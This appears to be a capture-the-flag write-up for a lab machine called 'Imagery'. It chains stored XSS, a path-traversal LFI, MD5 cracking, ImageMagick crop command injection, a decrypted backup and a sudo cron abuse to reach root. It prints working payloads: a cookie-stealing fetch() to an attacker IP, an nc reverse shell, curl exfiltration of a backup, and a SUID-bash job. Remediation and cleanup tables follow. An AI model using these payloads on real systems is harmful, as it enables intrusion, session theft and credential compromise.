<img src="Images/Imagery%20-%20logo.png" width="240">

# Attack Chain

```
Nmap → 22 (SSH) + 8000 (Flask "Image Gallery")
	 └─► Stored XSS in bug report → steal admin session cookie (SESSION_COOKIE_HTTPONLY = false)
		  └─► Admin panel log download → path-traversal LFI → source code disclosure
			   └─► db.json testuser MD5 cracked (<REDACTED>) → testuser session (is_testuser_account)
				    └─► ImageMagick crop param injection (convert, shell=True) → RCE as web
					     └─► /var/backup/*.zip.aes brute-forced (<REDACTED>) → old db.json → mark MD5 cracked (<REDACTED>)
						      └─► su mark → sudo charcol (NOPASSWD) auto-job runs as root → SUID bash → root
```

# Table of Contents

- [Introduction](#attack-chain)
- [Enumeration](#enumeration)
- [Findings](#findings)
- [Foothold](#foothold)
    - [Stored XSS to Admin Cookie](#stored-xss-to-admin-cookie)
    - [Admin Panel and LFI](#admin-panel-and-lfi)
    - [Source Code Review](#source-code-review)
    - [Cracking the testuser Hash](#cracking-the-testuser-hash)
    - [ImageMagick Crop Command Injection to RCE](#imagemagick-crop-command-injection-to-rce)
- [Lateral Movement](#lateral-movement)
    - [Encrypted Backup](#encrypted-backup)
    - [Cracking mark](#cracking-mark)
- [Privilege Escalation](#privilege-escalation)
- [Findings](#findings)
- [Remediation](#remediation)
- [Cleanup](#cleanup)

---
# Enumeration

A standard service scan showed only SSH and the web application:

```
nmap -sVC -oA scans/imagery 10.129.*.*

PORT     STATE SERVICE  VERSION
22/tcp   open  ssh      OpenSSH 9.7p1 Ubuntu 7ubuntu4.3 (Ubuntu Linux; protocol 2.0)
8000/tcp open  http-alt Werkzeug/3.1.3 Python/3.12.7
|_http-title: Image Gallery
```

Port 8000 served a Flask application (Werkzeug dev server) titled "Image Gallery".

![Imagery - web default](Images/Imagery%20-%20web%20default.png)

Registration and login were open, so an account was created and the authenticated area reviewed.

![Imagery - register](Images/Imagery%20-%20register.png)

![Imagery - logged in](Images/Imagery%20-%20logged%20in.png)

Inspecting the session cookie revealed two weak client-side settings:

![Imagery - cookie settings](Images/Imagery%20-%20cookie%20settings.png)

- `HttpOnly: false` - the session cookie is readable from JavaScript, so any XSS can exfiltrate it.
- `SameSite: None` - the cookie is sent cross-site, which also opens CSRF.

Uploading images did not yield XSS: the upload path HTML-encoded the returned values, so a payload injected through the image metadata/title was neutralised.

# Foothold

## Stored XSS to Admin Cookie

The upload path was a dead end, but the "Report a bug" feature stored attacker-controlled content that was later rendered in the admin panel. An admin bot browsed that panel, so a stored payload fired in the admin's browser.

![Imagery - report](Images/Imagery%20-%20report.png)

![Imagery - xss report](Images/Imagery%20-%20xss%20report.png)

The following bug report was submitted:

```
<img src=x onerror='fetch("http://10.10.*.*/?cookie=" + document.cookie)' >
```

With `HttpOnly` disabled, `document.cookie` contained the session cookie, which was exfiltrated to a listener on the attacker host:

```
python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
10.129.*.* - - [28/Dec/2026 19:52:10] "GET /?cookie=session=.eJw9jbEOgzAMRP_Fc4UEZcpER74iMolLLSUGxc6AEP-Ooqod793T3QmRdU94zBEcYL8M4RlHeADrK2YWcFYqteg571R0EzSW1RupVaUC7o1Jv8aPeQxhq2L_rkHBTO2irU6ccaVydB9b4LoBKrMv2w.azKv2A.JFhkuuPkH9w-kpzUe3YU9vZclRQ HTTP/1.1" 200 -
```

Replacing the local session cookie with the captured admin cookie granted access to the admin panel.

![Imagery - admin panel](Images/Imagery%20-%20admin%20panel.png)

## Admin Panel and LFI

The admin panel exposed a log-download feature that returned per-user login history (the `<username>.log` files created by the application at startup). Replaying the download request in Burp showed the filename was concatenated into a path without sanitisation, giving arbitrary file read via path traversal.

![Imagery - LFI confirmed](Images/Imagery%20-%20LFI%20confirmed.png)

We then retrieved `/proc/self/environ` to reveal the path of the user running the website.

![Imagery - web's path](Images/Imagery%20-%20web%27s%20path.png)

The environment of the running process confirmed the application layout:

```
PATH=/home/web/web/env/bin/pythonapp.py
HOME=/home/web
```

The LFI was then used to pull the application source for review.

## Source Code Review

`app.py` revealed the deliberately weakened session setting and the per-user log creation that underpinned the LFI:

```python
app_core.secret_key = os.urandom(24).hex()
app_core.config['SESSION_COOKIE_HTTPONLY'] = False
...
user_log_file_path = os.path.join(SYSTEM_LOG_FOLDER, f"{user_entry['username']}.log")
```

`config.py` exposed several issues worth noting: a hard-coded lockout-bypass fallback token (`default-secret-token-for-dev`), an incorrectly defined private range `172.0.0.0/12` (the real block is `172.16.0.0/12`, so `172.16–172.31` was never filtered by the URL-upload SSRF check), and the external binaries used for image processing:

```python
IMAGEMAGICK_CONVERT_PATH = '/usr/bin/convert'
EXIFTOOL_PATH = '/usr/bin/exiftool'
```

`db.json` contained two unsalted MD5 hashes:

```json
"admin@imagery.htb"    : "<REDACTED>"
"testuser@imagery.htb" : "<REDACTED>"
```

Reviewing `api_edit.py` showed the crop branch of `apply_visual_transform` building a shell command from user-controlled JSON with no sanitisation:

```python
if transform_type == 'crop':
    x = str(params.get('x'))
    y = str(params.get('y'))
    width = str(params.get('width'))
    height = str(params.get('height'))
    command = f"{IMAGEMAGICK_CONVERT_PATH} {original_filepath} -crop {width}x{height}+{x}+{y} {output_filepath}"
    subprocess.run(command, capture_output=True, text=True, shell=True, check=True)
```

`shell=True` with an f-string and no filtering (`float()` guards the other transforms, but crop does not) gave direct OS command injection. The only prerequisite was the `is_testuser_account` flag required by every `bp_edit` route.

## Cracking the testuser Hash

The admin MD5 did not crack, but the testuser hash did, via CrackStation:

```
<REDACTED> : <REDACTED>
```

Logging in as `testuser@imagery.htb:<REDACTED>` produced a session carrying `is_testuser_account`, unlocking the transform endpoints.

## ImageMagick Crop Command Injection to RCE

A small valid PNG was uploaded (passing both the extension and MIME checks), then its image ID was cropped through `/apply_visual_transform`. The injection was placed in `width`, and output was routed to stderr with a forced non-zero exit so the error-handler reflected it in the JSON response (`e.stderr`):

![Imagery - transform](Images/Imagery%20-%20transform.png)

![Imagery - crop intercept](Images/Imagery%20-%20crop%20intercept.png)

We intercepted the request with Burp, and modified it as follow 

```
POST /apply_visual_transform HTTP/1.1
Host: 10.129.*.*:8000
Content-Type: application/json
Cookie: session=<testuser session>

{"imageId":"402dba93-e374-4c7e-b4ca-fb13e0b56f79","transformType":"crop","params":{"x":0,"y":0,"width":"447; id ;","height":447}}
```

```
HTTP/1.1 500 INTERNAL SERVER ERROR
{"message":"Image transformation failed: convert:  `447' @ error/convert.c/ConvertImageCommand/3231.\nuid=1001(web) gid=1001(web) groups=1001(web)","success":false}
```

Command execution as `web` was confirmed. The payload was then upgraded to a reverse shell (a named-pipe one-liner, with the callback on a port outside the `OUTBOUND_BLOCKED_PORTS` set):

```
"width":"447; rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|bash -i 2>&1|nc 10.10.*.* 6767 >/tmp/f;"
```

```
penelope -p 6767

web@Imagery:~/web$
```

# Lateral Movement

## Encrypted Backup

An encrypted backup was found in `/var/backup`:

```
web@Imagery:~/web$ ls /var/backup
web_20250806_120723.zip.aes
```

It was exfiltrated to the attacker host and identified as an AES Crypt archive:

```
curl -X POST -F "files=@/var/backup/web_20250806_120723.zip.aes" http://10.10.*.*/upload

file web_20250806_120723.zip.aes
web_20250806_120723.zip.aes: AES encrypted data, version 2, created by "pyAesCrypt 6.1.1"
```

With no password recoverable from the host, it was brute-forced against a wordlist using a pyAesCrypt brute-forcer:

```
python3 dpyAesCrypt.py ../web_20250806_120723.zip.aes `fzf-wordlists`
...
[✅] Password found: <REDACTED>
[📁] File decrypted successfully as: web_20250806_120723.zip
```

## Cracking mark

The archive held an older version of the site, including a different `db.json` with two additional users, `mark` and `web`:

```
"mark@imagery.htb" : "<REDACTED>"
"web@imagery.htb"  : "<REDACTED>"
```

`mark`'s MD5 cracked via CrackStation:

```
mark : <REDACTED>
```

The password was reused for the local account:

```
web@Imagery:~/web$ su mark
Password:
mark@Imagery:/home/web/web$
```

# Privilege Escalation

`mark` could run the `charcol` backup tool as root without a password:

```
mark@Imagery:~$ sudo -l
User mark may run the following commands on Imagery:
    (ALL) NOPASSWD: /usr/local/bin/charcol
```

Charcol is a CLI backup suite that, among other features, manages its own cron jobs and explicitly does not validate the safety of scheduled commands. The interactive shell required an application passphrase, so the application password was first reset to default and switched to "no password" mode (the reset only requires the invoking user's own system password, which was known):

```
mark@Imagery:~$ sudo /usr/local/bin/charcol -R
[INFO] Enter system password for user 'mark' to confirm:
[INFO] System password verified successfully.
Charcol application password has been reset to default (no password mode).

mark@Imagery:~$ sudo /usr/local/bin/charcol
Are you sure you want to use 'no password' mode? (yes/no): yes
[INFO] Default application password choice saved to /root/.charcol/.charcol_config
```

Because `charcol` runs under `sudo`, any command it schedules executes as root. An automated job was added to copy `bash` and set it SUID:

```
charcol> auto add --schedule "* * * * *" --command "cp /bin/bash /home/mark/evil && chmod 4755 /home/mark/evil" --name "hacked"
[INFO] Auto job 'hacked' added successfully.
```

Once the job ran, the SUID binary dropped a root shell:

```
mark@Imagery:/home/web/web$ /home/mark/evil -p
evil-5.2# id
uid=1002(mark) gid=1002(mark) euid=0(root) groups=1002(mark)
```

> [!TIP]
> **Machine Rooted**

# Findings

|Finding|Severity|Impact|Remediation|
|---|---|---|---|
|ImageMagick crop parameters passed to `convert` via `shell=True` without sanitisation|Critical|Remote command execution as `web`|Use the argv list form of `subprocess`, validate crop values as integers|
|`charcol` runnable via `sudo` NOPASSWD and able to schedule arbitrary root cron jobs|Critical|Privilege escalation to root|Remove the NOPASSWD entry; restrict what `charcol` may schedule; drop privileges|
|Path-traversal LFI in the admin log-download feature|High|Full source and secret disclosure (`db.json`, config, bot creds)|Canonicalise and whitelist the requested filename; never trust user-supplied paths|
|Stored XSS in bug report combined with `SESSION_COOKIE_HTTPONLY = false`|High|Admin session hijack|Output-encode bug reports, set `HttpOnly`/`SameSite=Strict`, add a CSP|
|Unsalted MD5 password hashes and weak passwords|High|Offline cracking leading to account takeover|Use a slow salted KDF (bcrypt/argon2)|
|Secrets in cleartext backups readable by low-priv users (world-readable 664)|Medium|Credential and source disclosure|Restrict backup permissions/ownership, encrypt with a non-reused key|
|Lockout bypass header with a hard-coded default token; broken SSRF filter (`172.0.0.0/12`)|Medium|Unlimited brute force; internal network reach|Require a real secret, rate-limit; fix the private range to `172.16.0.0/12` and block metadata|

# Remediation

|#|Vulnerability|Fix|
|---|---|---|
|1|Crop command injection (`convert`, `shell=True`)|Call `subprocess.run([...])` with an argv list and no shell; coerce `x/y/width/height` to `int` and reject anything else, as the other transforms already do with `float()`|
|2|`charcol` NOPASSWD sudo + arbitrary root cron|Remove the `NOPASSWD` entry; have `charcol` refuse arbitrary `--command` values or run jobs as a dedicated low-privilege user; never let a root-run tool schedule unvalidated shell commands|
|3|Admin log-download LFI|Resolve the requested path and confirm it stays within the log directory (`os.path.realpath` + prefix check); whitelist known log names|
|4|Stored XSS and client-readable session cookie|Contextually output-encode stored bug reports; set `SESSION_COOKIE_HTTPONLY = True`, `SameSite=Strict`; add a restrictive Content-Security-Policy|
|5|Unsalted MD5 hashes and weak passwords|Migrate to argon2id/bcrypt with per-user salts; enforce password strength|
|6|Secrets in world-readable backups and hard-coded creds in `bot/admin.py`|Store the bot credentials outside source; set backups to `600` owned by root; use a non-reused encryption key not present on the host|
|7|Lockout bypass token and broken SSRF range|Remove the dev fallback token and rate-limit logins; correct the private range to `172.16.0.0/12`, block `169.254.169.254`, and validate the resolved IP after DNS resolution|

# Cleanup

|Artifact|Location|Action|
|---|---|---|
|Malicious bug report (XSS)|Application `bug_reports` store|Delete the stored report entry|
|Uploaded PNG + transformed outputs|`uploads/` and `uploads/admin/transformed/`|Remove the uploaded and generated image files and their `db.json` entries|
|Reverse-shell pipe|`/tmp/f`|`rm /tmp/f`|
|Charcol automated job|Charcol cron (`auto delete 7cd5b53c-1258-49ff-8f43-2154d617f60e`) and root crontab|Delete the `hacked` job|
|SUID bash|`/home/mark/evil`|`rm /home/mark/evil`|
|Charcol config change|`/root/.charcol/.charcol_config`|Restore the original application-password configuration|
|Exfiltrated backup|Attacker host|N/A (local to attacker)|

<div align="center">
  <img src="Images/Imagery%20-%20pwned.png" width="600" alt="Imagery has been Pwned">
</div>
